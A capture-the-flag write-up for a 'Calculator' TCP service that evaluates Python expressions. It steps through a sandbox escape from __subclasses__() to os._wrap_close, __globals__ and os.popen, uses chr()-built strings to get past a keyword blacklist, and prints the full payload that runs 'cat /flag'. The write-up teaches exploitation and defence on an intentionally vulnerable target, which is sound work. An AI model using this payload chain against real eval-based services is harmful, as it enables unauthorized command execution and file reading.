# Calculator — CTF Writeup

## Challenge Information

| Field          | Details               |
| -------------- | --------------------- |
| **Challenge**  | Calculator            |
| **Category**   | Misc                  |
| **Difficulty** | Medium                |
| **Points**     | 200                   |
| **Target**     | `172.31.45.248:30789` |
| **Goal**       | Retrieve `/flag`      |

> **Note:** This writeup documents exploitation of an intentionally vulnerable CTF service.

---

## 1. Initial Connection

The challenge provides a TCP calculator service.

```bash
nc 172.31.45.248 30789
```

The service responds with:

```text
Enter a mathematical expression:
```

### Basic calculation tests

I first checked whether the service behaved like a normal calculator:

```text
2+2
```

Output:

```text
= 4
```

Other tests:

```text
10*5
(2+3)*4
2**10
-1
```

The service successfully evaluated these expressions.

---

## 2. Testing Python Functionality

The calculator was not limited to basic mathematics.

I tested Python expressions such as:

```text
True
1==1
abs(-10)
len("hello")
"abc".upper()
"hello"[0]
```

Examples:

```text
len("hello")
= 5
```

and:

```text
"abc".upper()
= ABC
```

This indicated that the service was evaluating Python expressions rather than using a dedicated mathematical parser.

---

## 3. Python Introspection

I then tested Python's object hierarchy.

### Checking an object's class

```python
"abc".__class__
```

Result:

```text
<class 'str'>
```

Checking the base class:

```python
().__class__.__base__
```

Result:

```text
<class 'object'>
```

From `object`, Python exposes all subclasses:

```python
().__class__.__base__.__subclasses__()
```

This returned a large list of Python classes.

Among them was:

```text
<class 'os._wrap_close'>
```

This was interesting because `_wrap_close` is associated with Python's `os` module.

---

## 4. Locating `_wrap_close`

Instead of relying on the position of the class in the subclass list, I searched for it by name:

```python
next(x for x in ().__class__.__base__.__subclasses__() if x.__name__=="_wrap_close")
```

Result:

```text
<class 'os._wrap_close'>
```

This gave access to the class without importing anything.

---

## 5. Accessing `__globals__`

The next step was to inspect the globals associated with the class's initializer.

A direct attempt such as:

```python
...__init__.__globals__
```

was blocked:

```text
hacker detected!
```

The challenge clearly contained a blacklist for dangerous identifiers.

### Bypassing the blacklist

Instead of writing `__globals__` directly, I constructed the string dynamically:

```python
chr(95)*2+"g"+"l"+"o"+"b"+"a"+"l"+"s"+chr(95)*2
```

This produces:

```text
__globals__
```

Then I used `getattr()` to access it:

```python
getattr(
    next(x for x in ().__class__.__base__.__subclasses__()
    if x.__name__=="_wrap_close").__init__,
    chr(95)*2+"g"+"l"+"o"+"b"+"a"+"l"+"s"+chr(95)*2
)
```

This successfully returned the globals dictionary belonging to the `os` module.

---

## 6. Discovering Useful `os` Functions

The globals dictionary contained functions from Python's `os` module, including:

```text
listdir
getcwd
open
system
popen
```

I used its `get()` method to retrieve functions dynamically.

For example:

```python
getattr(
    ...globals...,
    "get"
)("listdir")
```

This returned:

```text
<built-in function listdir>
```

---

## 7. Confirming `/flag` Exists

Using `listdir()` on the root directory:

```python
getattr(...globals...,"get")("listdir")(".")
```

returned:

```text
['bin', 'boot', 'dev', 'etc', 'home', 'lib',
 'lib32', 'lib64', 'libx32', 'media', 'mnt',
 'opt', 'proc', 'root', 'run', 'sbin', 'srv',
 'sys', 'supervisord.log', 'supervisord.pid',
 'flag', 'calc.py']
```

This confirmed that the container contained:

```text
/flag
```

and also:

```text
/calc.py
```

---

## 8. Direct File Reading Attempts

I attempted to use `open()` to read `/flag`.

For example:

```python
getattr(...globals...,"get")("open")("/flag")
```

and:

```python
getattr(...globals...,"get")("open")("/flag").read()
```

These resulted in:

```text
Invalid expression
```

So although `open()` could be retrieved, this particular expression structure was rejected by the calculator.

---

## 9. Discovering `popen`

I then retrieved `popen` dynamically.

The string was constructed with character codes:

```python
chr(112)+chr(111)+chr(112)+chr(101)+chr(110)
```

which produces:

```text
popen
```

The resulting expression returned:

```text
<function popen at 0x...>
```

This confirmed that `os.popen` was accessible.

---

## 10. Testing Command Execution

I used `popen()` with a harmless command:

```text
ls /
```

The command was dynamically constructed as:

```python
chr(108)+chr(115)+" "+chr(47)
```

which produces:

```text
ls /
```

The result was:

```text
<os._wrap_close object at 0x...>
```

So command execution worked.

---

## 11. Reading `popen()` Output

Calling `.read()` directly:

```python
popen("ls /").read(1000)
```

was rejected:

```text
Invalid expression
```

However, retrieving the `read` method through `getattr()` worked.

The successful pattern was:

```python
getattr(popen("ls /"),"read")()
```

This returned the command output:

```text
bin
boot
calc.py
dev
etc
flag
home
lib
lib32
lib64
libx32
media
mnt
opt
proc
root
run
sbin
srv
supervisord.log
supervisord.pid
sys
tmp
usr
var
```

This was the final piece needed.

---

## 12. Reading `/flag`

The final command executed was:

```text
cat /flag
```

To avoid the blacklist, the command was dynamically constructed:

```python
chr(99)+chr(97)+chr(116)+" "+chr(47)+chr(102)+chr(108)+chr(97)+chr(103)
```

which produces:

```text
cat /flag
```

The final expression used:

```python
getattr(
    getattr(
        getattr(
            next(
                x for x in ().__class__.__base__.__subclasses__()
                if x.__name__=="_wrap_close"
            ).__init__,
            chr(95)*2+"g"+"l"+"o"+"b"+"a"+"l"+"s"+chr(95)*2
        ),
        "get"
    )(chr(112)+chr(111)+chr(112)+chr(101)+chr(110))(
        chr(99)+chr(97)+chr(116)+" "+chr(47)+chr(102)+chr(108)+chr(97)+chr(103)
    ),
    "read"
)()
```

The service returned:

```text
ctf{Bl0cK_4ll_3v4l_Func7!0ns}
```

---

# Flag

```text
ctf{Bl0cK_4ll_3v4l_Func7!0ns}
```

---

# Exploitation Chain

The complete attack chain was:

```text
Python expression evaluation
        ↓
Object introspection
        ↓
().__class__.__base__
        ↓
object.__subclasses__()
        ↓
os._wrap_close
        ↓
__init__.__globals__
        ↓
os module globals
        ↓
os.popen
        ↓
Command execution
        ↓
cat /flag
        ↓
getattr(..., "read")()
        ↓
FLAG
```

## Key Takeaways

* The calculator evaluated Python expressions rather than restricting input to mathematical operations.
* Python's object hierarchy exposed powerful classes through `__subclasses__()`.
* `os._wrap_close` provided a path to the `os` module's global namespace.
* A blacklist attempted to block dangerous identifiers such as `__globals__` and `eval`.
* Dynamic string construction using `chr()` bypassed those textual restrictions.
* `os.popen()` provided command execution.
* `getattr(..., "read")()` allowed the command output to be retrieved.
* The final objective was achieved by executing `cat /flag`.

## Vulnerability Summary

The core issue was **unsafe evaluation of attacker-controlled Python expressions combined with an ineffective blacklist-based security mechanism**.

A blacklist cannot reliably secure an environment where arbitrary Python introspection and function access remain available.
